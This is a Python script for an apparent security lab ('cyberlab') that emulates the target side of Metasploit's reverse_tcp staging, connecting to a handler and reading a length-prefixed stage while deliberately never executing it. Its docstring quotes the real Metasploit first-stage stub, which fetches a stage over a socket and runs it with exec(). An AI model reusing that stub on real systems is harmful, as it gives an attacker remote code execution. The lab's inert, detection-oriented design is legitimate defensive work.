#!/usr/bin/env python3
"""Reverse_tcp staging TARGET side, wire-format emulator for cyberlab.

The real Metasploit 4.15.0 first-stage Python stub (lib/msf/core/payload/python/reverse_tcp.rb)
opens a socket to the handler, reads a 4-byte big-endian length, reads that many bytes of stage,
then executes them with exec():

    s=socket.socket(2,socket.SOCK_STREAM)
    s.connect((HOST, PORT))
    l=struct.unpack('>I',s.recv(4))[0]
    d=s.recv(l)
    while len(d)<l: d+=s.recv(l-len(d))
    exec(d,{'s':s})

The prefix byte order is set per architecture in the pinned source: the Python handler packs it
big-endian (python/reverse_tcp.rb, pack("N"), read as '>I' above), while the Windows x86 handler
packs it little-endian (lib/msf/core/payload/windows.rb, pack('V'), read natively by the x86
block_recv stager). LENGTH_FORMAT below mirrors that per mode.

This emulator reproduces the connect and the length-prefixed read so the staging exchange appears
on the wire, but it DELIBERATELY DOES NOT exec the stage (references/safety.md rule 2): it records
the bytes and exits. Nothing from the handler is ever executed.
"""
import os
import socket
import struct
import sys
import time

HANDLER = os.environ.get("HANDLER_IP", "victim")
PORT = int(os.environ.get("STAGE_PORT", "4444"))
MODE = sys.argv[1] if len(sys.argv) > 1 else os.environ.get("MODE", "python-stage")

# struct format of the 4-byte stage length prefix, per mode (Metasploit 4.15.0 source).
LENGTH_FORMAT = {"python-stage": ">I", "windows-stage": "<I"}


def stage_length(mode, header):
    """Decode the 4-byte length prefix the handler sent for this mode."""
    return struct.unpack(LENGTH_FORMAT[mode], header)[0]


def connect():
    # ~2 s sleep so the lab is still up when cyberlab reads addresses, and the handler is listening.
    time.sleep(2)
    for _ in range(10):
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.connect((HANDLER, PORT))
            return s
        except OSError:
            time.sleep(1)
    print("could not reach the handler", file=sys.stderr)
    return None


def main():
    s = connect()
    if s is None:
        return 1
    if MODE == "benign":
        s.sendall(b"GET /ok HTTP/1.0\r\n\r\n")
        data = s.recv(4096)
        s.close()
        print("benign mode: ordinary request/response, %d bytes, no stage read" % len(data))
        return 0
    # Read the 4-byte stage length (byte order per mode), then the stage. Do NOT exec it.
    header = s.recv(4)
    if len(header) < 4:
        print("handler sent no length prefix", file=sys.stderr)
        s.close()
        return 1
    length = stage_length(MODE, header)
    stage = b""
    while len(stage) < length:
        chunk = s.recv(length - len(stage))
        if not chunk:
            break
        stage += chunk
    s.close()
    # The stage is received and recorded only; it is never executed (no exec/eval).
    print("read %s: %d-byte length-prefixed stage, NOT executed (inert lab)" % (MODE, len(stage)))
    return 0


if __name__ == "__main__":
    sys.exit(main())
